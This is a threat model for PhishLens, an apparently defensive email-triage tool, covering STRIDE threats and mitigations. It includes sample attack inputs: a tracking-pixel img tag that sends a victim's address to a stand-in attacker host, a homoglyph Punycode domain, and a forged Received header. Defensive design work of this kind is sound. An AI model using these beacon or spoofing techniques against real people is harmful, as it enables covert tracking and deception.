# PhishLens — Threat Model & Security Architecture

**Document Version:** 1.0.0  
**Status:** Approved for Milestone M0  
**Project:** PhishLens (Project 03)  
**Classification:** Defensive Cybersecurity Tooling  

---

## 1. Threat Modeling Overview & Methodology

Because PhishLens processes deliberately hostile, unauthenticated, and deceptive data (phishing campaigns, malware payloads, crafted exploit headers), the security posture of the platform itself is a critical priority. 

This threat model applies the **STRIDE** methodology (Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, Elevation of Privilege) combined with relevant **MITRE ATT&CK** techniques for Initial Access and Defense Evasion (e.g., T1566 Phishing, T1204 User Execution, T1036 Masquerading).

---

## 2. Assets to Protect

1. **Host & Analyst Workstation**: The operating system, memory space, and file system where PhishLens executes. Must never be compromised by analyzing weaponized attachments or URLs.
2. **Confidential Message Content & PII**: Legitimate corporate communications, credentials, or PII contained in triage emails. Must not leak to unauthorized cloud APIs or insecure logs.
3. **Analyst Operational Security (OPSEC)**: Preventing threat actors from knowing that their email is under investigation (e.g., through tracking pixels, web beacons, or unique URL detonation).
4. **Third-Party API Credentials**: VirusTotal and AbuseIPDB API keys stored on the analyst's machine.
5. **Forensic Integrity of Evidence**: The chain of custody and cryptographic verification results stored in the SQLite database, preventing tampering or false exoneration of attacks.

---

## 3. STRIDE Threat Analysis Matrix

| Threat Category | Threat Scenario | Impact | Severity | Mitigation in PhishLens |
|---|---|---|---|---|
| **Spoofing** | Adversary injects fake `Received` headers or crafts a forged `Authentication-Results` header to claim SPF/DKIM passed upstream. | False exoneration of phishing attacks. | **HIGH** | Treat all existing `Authentication-Results` as untrusted telemetry unless the `authserv-id` matches a trusted border MTA. Re-execute independent cryptographic verification. Validate Received IP chain. |
| **Tampering** | Malicious actor modifies email transit path or re-signs modified message body. | Undetected payload alteration. | **MEDIUM** | Strict verification of DKIM `bh=` body hashes against computed SHA-256 digests. Verification of ARC instance seal chains. |
| **Repudiation** | Lack of verifiable audit trail for analyzed incidents in SOC. | Inability to prove when an email arrived or what findings triggered escalation. | **LOW** | Immutable case storage in SQLite with original raw byte SHA-256 digests and timestamped evidence records. |
| **Information Disclosure** | Automatically uploading full email bodies, confidential text, or attachments to external multi-tenant scanning services (e.g., public VirusTotal). | Data breach of confidential corporate data or private personal emails. | **CRITICAL** | **Zero Payload Upload Rule**: Only one-way cryptographic hashes (SHA-256), parsed domain names, or IP addresses are queried. Full files are NEVER uploaded. All external queries require explicit consent. |
| **Information Disclosure** | Fetching remote images or automatically visiting URLs embedded in an email, alerting the adversary and confirming analyst activity. | Threat actor learns target IP, user-agent, and email validity; burns undercover analysis. | **CRITICAL** | **Zero Web Request Invariant**: PhishLens NEVER makes automatic HTTP requests to URLs, HTML img sources, or CSS backgrounds extracted from emails. |
| **Denial of Service** | Malicious actor sends a "MIME bomb" (thousands of nested multipart layers) or decompression bomb inside an archive. | Exhaustion of analyst workstation CPU/RAM, crashing analysis tools. | **HIGH** | Configurable, non-bypassable resource limits: max email size (25 MB), max header lines (500), max MIME parts (100), max attachment size (20 MB), and archive recursion depth limit (3). |
| **Elevation of Privilege** | Threat actor crafts a weaponized attachment (e.g., macro-enabled Office doc, LNK, HTA, or executable) designed to compromise the analyst machine upon opening. | Complete takeover of the analyst workstation. | **CRITICAL** | **Zero Execution Invariant**: Attachments are NEVER executed or launched in background runtimes. File attributes and hashes are extracted statically using pure byte inspection and magic byte sniffing. |

---

## 4. Specific Attack Vectors & Mitigations

### 4.1 Decompression Bombs & Nested Archives
- **Attack**: An attacker sends an archive (`.zip`, `.tar.gz`) that decompresses from 10 KB to 100 GB (zip bomb), or nests archives 50 levels deep.
- **Defensive Control**:
  - Purely static inspection of archive headers where possible.
  - Hard limit on extraction byte ratio (max 10x compression ratio allowed).
  - Maximum archive depth fixed to 3 levels.
  - Overall attachment extraction ceiling set to 20 MB per file, 50 MB total.

### 4.2 Unicode Homoglyph & Confusable Attacks
- **Attack**: Attacker registers `xn--microsft-e1a.com` (rendered as `microsоft.com` with a Cyrillic 'о') to bypass visual inspection.
- **Defensive Control**:
  - Conversion of all domains to ASCII Punycode via `idna.encode()` and reverse Unicode decomposition via `idna.decode()`.
  - Detection of mixed-script characters in single labels.
  - Normalized Levenshtein distance matching against protected brand lists.

### 4.3 Tracking Beacons and Previews
- **Attack**: An email contains `<img src="https://attacker.com/pixel.png?victim=target@company.com">` or a URL that invalidates a one-time credential token when previewed.
- **Defensive Control**:
  - No HTML rendering engine or headless browser is invoked during parsing.
  - URLs are extracted via regular expressions and HTML tokenizers without network fetching.
  - All rendered UI elements defang URLs and disable active hyperlink navigation.

### 4.4 Forged Received Header Injection
- **Attack**: An attacker adds fake `Received: from mail.bank.com (1.2.3.4)` at the bottom of the email before sending it through their real host.
- **Defensive Control**:
  - Received header parsing proceeds top-to-bottom starting from the trusted internal border gateway.
  - Any headers below an untrusted or public IP boundary are marked as unverified and inspected for chronological anomalies.
  - Time stamps must not travel backward in time.

---

## 5. Residual Risk & Operational Guardrails

| Residual Risk | Context | Operational Guardrail |
|---|---|---|
| **Novel Zero-Day Exploits in Python stdlib parsers** | Highly complex, corrupted MIME payloads targeting parser bugs. | Run PhishLens within an unprivileged user process or containerized sandbox. |
| **DNS Poisoning / Cache Manipulation** | Adversary poisons local DNS to fake SPF/DMARC TXT records. | Use trusted internal recursive DNS resolvers or secure DNS-over-HTTPS (DoH). |
| **Analyst Manual De-obfuscation** | Analyst manually copies a defanged URL and opens it in their personal browser. | SOC operational protocol must mandate that detonating links occurs only in dedicated air-gapped sandboxes. |
